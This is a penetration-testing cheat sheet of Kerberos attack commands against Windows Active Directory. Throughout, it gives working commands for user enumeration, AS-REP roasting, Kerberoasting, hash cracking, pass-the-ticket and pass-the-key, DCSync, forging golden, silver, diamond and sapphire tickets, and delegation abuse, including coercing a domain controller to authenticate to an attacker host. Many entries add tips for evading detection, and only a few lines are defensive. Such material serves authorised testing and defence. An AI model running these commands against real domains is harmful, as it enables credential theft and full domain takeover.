---
title: "Kerberos Cheat Sheet: User Discovery, Roasting and Tickets"
description: "Kerberos user discovery, roasting, key-based authentication, forged tickets, delegation and ticket handling."
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---
# Kerberos

<p><i class="fa-ticket" style="color:yellow;">:ticket:</i> <strong>88/TCP &amp; UDP</strong></p>

**Port details:** 88/TCP and UDP; related password service 464/TCP and UDP

## Quick start

{% code title="Identify the KDC and locate its DNS name" overflow="wrap" %}
```bash
TARGET=192.0.2.10
DOMAIN=lab.example
USER=analyst

nmap -sV -p 88 "$TARGET"
dig @"$TARGET" "_kerberos._tcp.$DOMAIN" SRV +short
```
{% endcode %}


Examples below also include Windows tools, client-console instructions and optional alternatives. Replace illustrative addresses, domains and credentials before use. Blocks labeled **Reference template** need completion; they are not ready-to-run shell commands.

<details open>

<summary>User discovery and AS-REP roasting</summary>

Enumeration identifies candidate users, not passwords. AS-REP roasting needs preauthentication disabled. Impacket may expose the script as `GetNPUsers.py`; match the installed command name.

{% code title="Check a short candidate username list" overflow="wrap" %}
```bash
kerbrute userenum --dc "$TARGET" -d "$DOMAIN" users.txt
```
{% endcode %}

{% code title="Request AS-REPs for candidates without preauthentication" overflow="wrap" %}
```bash
impacket-GetNPUsers "$DOMAIN/" -dc-ip "$TARGET" -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
```
{% endcode %}

{% code title="Reference template: No credentials needed — only a username list (DONT_REQ_PREAUTH accounts)" overflow="wrap" %}
```text
python3 GetNPUsers.py domain.com/ -dc-ip <DC_IP> -usersfile users.txt -no-pass -format hashcat -outputfile asrep.hashes
```
{% endcode %}

{% code title="With valid creds, finds DONT_REQ_PREAUTH accounts itself" overflow="wrap" %}
```text
GetNPUsers.py domain.com/user:password -request -format hashcat -outputfile asrep.hashes
```
{% endcode %}

{% code title="/format:hashcat outputs the $krb5asrep$ hash directly" overflow="wrap" %}
```batch
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt /nowrap
```
{% endcode %}

{% code title="Quieter; single Event ID 4768 for AS-REQ" overflow="wrap" %}
```batch
Rubeus.exe asreproast /user:jsmith /format:hashcat /nowrap
```
{% endcode %}

{% code title="$krb5asrep$23$ prefix" overflow="wrap" %}
```bash
hashcat -m 18200 -a 0 asrep.hashes rockyou.txt
```
{% endcode %}

{% code title="Requires GenericWrite/GenericAll over the target; remember to revert" overflow="wrap" %}
```powershell
Set-DomainObject -Identity jsmith -XOR @{useraccountcontrol=4194304} -Verbose
```
{% endcode %}

</details>

<details open>

<summary>SPNs and Kerberoasting with an account</summary>

Select the offline cracking mode from the returned hash format and encryption type; TGS tickets are not always RC4.

{% code title="List SPNs; password is prompted" overflow="wrap" %}
```bash
impacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip "$TARGET"
```
{% endcode %}

{% code title="Request service tickets for discovered SPNs" overflow="wrap" %}
```bash
impacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip "$TARGET" -request -outputfile tgs.txt
```
{% endcode %}

{% code title="No special privileges — any domain user can query SPNs" overflow="wrap" %}
```text
setspn -T domain.com -Q */*
```
{% endcode %}

{% code title="User-account SPNs matter — machine accounts have 120-char random passwords" overflow="wrap" %}
```powershell
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName | Select Name,ServicePrincipalName
```
{% endcode %}

{% code title="PowerView function — no Rubeus/binary needed" overflow="wrap" %}
```powershell
Get-DomainUser -SPN | Select samaccountname,serviceprincipalname
```
{% endcode %}

{% code title="Reference template: Drop -request to enumerate only; recon before noisy roasting" overflow="wrap" %}
```text
python3 GetUserSPNs.py domain.com/user:password -dc-ip <DC_IP>
```
{% endcode %}

{% code title="UAC flag 0x400000 / DONT_REQ_PREAUTH" overflow="wrap" %}
```powershell
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth
```
{% endcode %}

{% code title="Targets the userAccountControl pre-auth bit" overflow="wrap" %}
```powershell
Get-DomainUser -PreauthNotRequired -Verbose | Select samaccountname
```
{% endcode %}

{% code title="TRUSTED_FOR_DELEGATION (UAC 0x80000) — high-value delegation targets" overflow="wrap" %}
```powershell
Get-DomainComputer -Unconstrained | Select dnshostname
```
{% endcode %}

{% code title="msDS-AllowedToDelegateTo populated = constrained delegation" overflow="wrap" %}
```powershell
Get-DomainComputer -TrustedToAuth | Select dnshostname,msds-allowedtodelegateto
```
{% endcode %}

{% code title="Reference template: Service ticket is RC4/AES encrypted with the service account&#x27;s password hash" overflow="wrap" %}
```text
python3 GetUserSPNs.py domain.com/user:password -dc-ip <DC_IP> -request -outputfile kerb.hashes
```
{% endcode %}

{% code title="Avoids requesting every SPN at once (less Event ID 4769 noise)" overflow="wrap" %}
```text
GetUserSPNs.py domain.com/user:password -request-user svc_sql -outputfile svc_sql.hash
```
{% endcode %}

{% code title="/nowrap keeps the hash on one line for hashcat" overflow="wrap" %}
```batch
Rubeus.exe kerberoast /outfile:hashes.txt /nowrap
```
{% endcode %}

{% code title="Quieter than roasting the whole domain" overflow="wrap" %}
```batch
Rubeus.exe kerberoast /user:svc_sql /domain:domain.com /nowrap
```
{% endcode %}

{% code title="AES-encrypted tickets (mode 19700) crack far slower than RC4 (13100)" overflow="wrap" %}
```batch
Rubeus.exe kerberoast /rc4opsec /tgtdeleg /nowrap
```
{% endcode %}

{% code title="Recon — see which accounts still allow RC4 before roasting" overflow="wrap" %}
```batch
Rubeus.exe kerberoast /stats
```
{% endcode %}

{% code title="$krb5tgs$23$ prefix = RC4" overflow="wrap" %}
```bash
hashcat -m 13100 -a 0 hashes.txt rockyou.txt
```
{% endcode %}

{% code title="$krb5tgs$18$ = AES256, $krb5tgs$17$ = AES128" overflow="wrap" %}
```bash
hashcat -m 19700 -a 0 hashes.txt rockyou.txt
```
{% endcode %}

</details>

<details open>

<summary>Ticket-based access and next steps</summary>

Use a real ticket cache, a service-matching hostname, working domain/DC resolution and synchronized time. Setting KRB5CCNAME alone creates no ticket.

{% code title="Use an existing ccache with hostname-based SMB access" overflow="wrap" %}
```bash
export KRB5CCNAME="$PWD/analyst.ccache"
impacket-smbclient -k -no-pass "$DOMAIN/$USER@dc01.$DOMAIN"
```
{% endcode %}

{% code title="Reference template: Pass-the-Ticket — works for TGT or TGS" overflow="wrap" %}
```text
Rubeus.exe ptt /ticket:<base64_or_kirbi>
```
{% endcode %}

{% code title="Requires elevation; export with /service or /luid filters" overflow="wrap" %}
```batch
Rubeus.exe dump /service:krbtgt /nowrap
```
{% endcode %}

{% code title="Recon — spot delegatable TGTs and high-value sessions" overflow="wrap" %}
```batch
Rubeus.exe triage
```
{% endcode %}

{% code title="Move tickets between Rubeus (Windows) and impacket (Linux) workflows" overflow="wrap" %}
```bash
python3 ticketConverter.py ticket.kirbi ticket.ccache
```
{% endcode %}

{% code title="Verify a PtT/OPtH before launching follow-on tooling" overflow="wrap" %}
```text
klist  /  kerberos::list (mimikatz)  /  klist (Linux)
```
{% endcode %}

{% code title="Reference template: RC4-only requests stand out; AES blends with legitimate traffic" overflow="wrap" %}
```text
Rubeus.exe asktgt /user:u /aes256:<KEY> /opsec /nopreauth ...
```
{% endcode %}

{% code title="Reference template: Single reset keeps the old key valid (N-1) — two resets are required" overflow="wrap" %}
```text
kgtgt rotation: reset krbtgt twice (with replication between resets)
```
{% endcode %}

{% code title="Reference template: Enforce AES-only and use long (25+ char) gMSA service-account passwords" overflow="wrap" %}
```text
Monitor Event ID 4769 (TGS request) with RC4 etype 0x17 from non-standard accounts
```
{% endcode %}

</details>

<details open>

<summary>Overpass-the-Hash and Pass-the-Key</summary>

Requires the account key matching an encryption type accepted by the KDC. Rubeus/Mimikatz examples run on Windows; Impacket examples run from the assessment host. Replace placeholders before use.

{% code title="Reference template: Uses RC4 etype — encrypts the AS-REQ timestamp with the NT hash" overflow="wrap" %}
```text
Rubeus.exe asktgt /user:Administrator /rc4:<NTLM_HASH> /domain:domain.com /ptt
```
{% endcode %}

{% code title="Reference template: Get AES keys from mimikatz sekurlsa::ekeys; /opsec mimics normal client behaviour" overflow="wrap" %}
```text
Rubeus.exe asktgt /user:Administrator /aes256:<AES256_KEY> /domain:domain.com /ptt /opsec
```
{% endcode %}

{% code title="Reference template: Linux equivalent of overpass-the-hash" overflow="wrap" %}
```text
python3 getTGT.py domain.com/Administrator -hashes :<NTLM_HASH> -dc-ip <DC_IP>
```
{% endcode %}

{% code title="Reference template: Pass-the-key — RC4-less, stealthier" overflow="wrap" %}
```text
python3 getTGT.py domain.com/Administrator -aesKey <AES256_KEY> -dc-ip <DC_IP>
```
{% endcode %}

{% code title="Then run psexec.py -k -no-pass domain.com/Administrator@target" overflow="wrap" %}
```bash
export KRB5CCNAME=Administrator.ccache
```
{% endcode %}

{% code title="Reference template: Prefer /aes256 over /ntlm to keep tickets AES-encrypted" overflow="wrap" %}
```text
mimikatz # sekurlsa::pth /user:Administrator /domain:domain.com /aes256:<KEY> /run:powershell.exe
```
{% endcode %}

</details>

<details open>

<summary>Forged tickets and key prerequisites</summary>

Golden tickets need a suitable krbtgt key and domain identifiers; silver tickets need the target service key. DCSync requires replication rights. Additional PAC validation and current domain policy affect usability. Ellipsis-containing examples are incomplete references.

{% code title="Requires Domain Admin / replication rights" overflow="wrap" %}
```text
mimikatz # lsadump::dcsync /domain:domain.com /user:krbtgt
```
{% endcode %}

{% code title="Reference template: Use /aes256:&lt;key&gt; instead of /krbtgt for AES; default lifetime is 10 years" overflow="wrap" %}
```text
mimikatz # kerberos::golden /user:Administrator /domain:domain.com /sid:S-1-5-21-... /krbtgt:<NTLM> /id:500 /ptt
```
{% endcode %}

{% code title="Reference template: RC4 Golden Tickets trigger encryption-downgrade detections" overflow="wrap" %}
```text
Rubeus.exe golden /aes256:<KRBTGT_AES> /user:Administrator /id:500 /domain:domain.com /sid:S-1-5-21-... /ptt
```
{% endcode %}

{% code title="Reference template: Add -aesKey for AES; load with KRB5CCNAME=Administrator.ccache" overflow="wrap" %}
```text
python3 ticketer.py -nthash <KRBTGT_NTLM> -domain-sid S-1-5-21-... -domain domain.com Administrator
```
{% endcode %}

{% code title="Reference template: Silver = service-scoped, no DC contact, far harder to detect than Golden" overflow="wrap" %}
```text
mimikatz # kerberos::golden /user:Administrator /domain:domain.com /sid:<SID> /target:srv.domain.com /service:cifs /rc4:<MACHINE_NTLM> /ptt
```
{% endcode %}

{% code title="Reference template: Machine hash grants cifs/host/etc. on that single server" overflow="wrap" %}
```text
python3 ticketer.py -nthash <MACHINE_NTLM> -domain-sid <SID> -domain domain.com -spn cifs/srv.domain.com Administrator
```
{% endcode %}

{% code title="Reference template: More legitimate-looking than a Golden Ticket — uses a genuine AS-REQ" overflow="wrap" %}
```text
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /krbkey:<KRBTGT_AES> /ptt
```
{% endcode %}

{% code title="Reference template: Embeds an authentic privileged PAC — defeats PAC validation checks" overflow="wrap" %}
```text
Rubeus.exe golden /sapphire ... /user:lowpriv /service:krbtgt ...
```
{% endcode %}

</details>

<details open>

<summary>Delegation abuse</summary>

First identify the actual delegation configuration and usable account/key. Monitoring another session requires appropriate local access. RBCD changes need rights over the target attribute; record and restore its original value. Creating computer accounts is separately permission-dependent.

{% code title="On an unconstrained host, inbound TGTs land in LSASS — capture and reuse them" overflow="wrap" %}
```batch
Rubeus.exe monitor /interval:5 /nowrap
```
{% endcode %}

{% code title="Combine with Rubeus monitor to capture the DC&#x27;s TGT, then DCSync" overflow="wrap" %}
```text
SpoolSample.exe DC$ ATTACKER_UNCONSTRAINED_HOST
```
{% endcode %}

{% code title="Reference template: Account has msDS-AllowedToDelegateTo set; the SPN service part can be swapped" overflow="wrap" %}
```text
python3 getST.py -spn cifs/target.domain.com -impersonate Administrator -dc-ip <DC_IP> domain.com/svc_account:password
```
{% endcode %}

{% code title="Reference template: /altservice exploits the unenforced service-class field to reach ldap/host/etc." overflow="wrap" %}
```text
Rubeus.exe s4u /user:svc_web /rc4:<HASH> /impersonateuser:Administrator /msdsspn:cifs/target.domain.com /altservice:host,ldap /ptt
```
{% endcode %}

{% code title="Needs GenericWrite/GenericAll over TARGET$; classic MachineAccountQuota abuse" overflow="wrap" %}
```powershell
Set-DomainComputer -Identity TARGET$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
```
{% endcode %}

{% code title="Create FAKE01$ first via addcomputer.py (MAQ default = 10)" overflow="wrap" %}
```bash
python3 rbcd.py -delegate-from FAKE01$ -delegate-to TARGET$ -action write domain.com/user:password
```
{% endcode %}

{% code title="FAKE01$ now trusted to delegate to TARGET$ — full takeover of that host" overflow="wrap" %}
```bash
python3 getST.py -spn cifs/TARGET.domain.com -impersonate Administrator domain.com/FAKE01$:password
```
{% endcode %}

{% code title="Default ms-DS-MachineAccountQuota lets any domain user add 10 computers" overflow="wrap" %}
```bash
python3 addcomputer.py -computer-name 'FAKE01$' -computer-pass 'Pass123' domain.com/user:password
```
{% endcode %}

</details>

## Troubleshooting

| Symptom | Check next |
| --- | --- |
| KRB_AP_ERR_SKEW | Compare client and KDC time; fix the clock and retry. |
| KDC_ERR_PREAUTH_REQUIRED | The account requires preauthentication; that candidate is not AS-REP roastable by this method. |
| KDC_ERR_S_PRINCIPAL_UNKNOWN | Check hostname, requested SPN and realm; an IP often cannot replace the service hostname. |

## References and next steps

- [Kerbrute upstream](https://github.com/ropnop/kerbrute)
- [Impacket GetNPUsers](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)
- [Impacket GetUserSPNs](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py)
- [AS-REP roasting: Forest](../hackthebox/windows-easy/forest-hackthebox-writeup.md)
- [Kerberoasting: Active](../hackthebox/windows-easy/active-hackthebox-writeup.md)
- [Kerberos attack methodology](../active-directory/kerberos/README.md)
